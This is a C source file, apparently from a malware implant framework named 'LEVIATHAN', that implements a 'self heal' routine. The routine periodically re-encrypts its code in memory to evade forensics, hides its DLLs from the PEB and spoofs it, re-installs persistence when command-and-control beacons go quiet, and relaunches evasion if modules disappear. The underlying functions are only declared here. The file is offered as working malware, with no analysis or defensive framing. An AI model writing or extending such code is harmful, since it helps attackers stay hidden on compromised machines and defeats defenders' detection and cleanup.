/*
 * LEVIATHAN — SELF HEAL (Tier 2, Defense)
 * Last-resort recovery:
 *   - Re-encrypts .text in RAM every 5 s (memory-forensics evasion).
 *   - Re-hides our DLLs from the PEB every 60 s.
 *   - Every 5 min: re-fires AI self-heal, re-lays persistence if
 *     beacons have been flat, and re-launches the evade stack if the
 *     module inventory suddenly shrinks.
 *
 * All actions are idempotent — safe to run as often as the cadence
 * allows.
 */

#include "../include/roles.h"
#include "../include/platform.h"

extern void mf_encrypt_memory(void);
extern void mf_hide_dlls(void);
extern void mf_spoof_peb(void);

static u64 g_sh_last_full_pass;

void lv_role_self_heal(void) {
    static u64 last_mem_protect;
    u64 now = lv_plat_now_ms();
    if (now - last_mem_protect > 5000) {
        mf_encrypt_memory();
        last_mem_protect = now;
    }

    static u64 last_dll_hide;
    if (now - last_dll_hide > 60000) {
        mf_hide_dlls();
        mf_spoof_peb();
        last_dll_hide = now;
    }

    if (now - g_sh_last_full_pass < 300000) return;
    g_sh_last_full_pass = now;

    lv_ai_self_heal_check();

    if (g_state.beacon_count == 0 ||
        (now - g_state.last_beacon) > 5 * 60 * 1000) {
        lv_persist_all();
    }

    static u32 last_module_count;
    if (last_module_count != 0 &&
        g_state.mod_count + 1 < last_module_count) {
        lv_evade_init();
    }
    last_module_count = g_state.mod_count + 1;
}
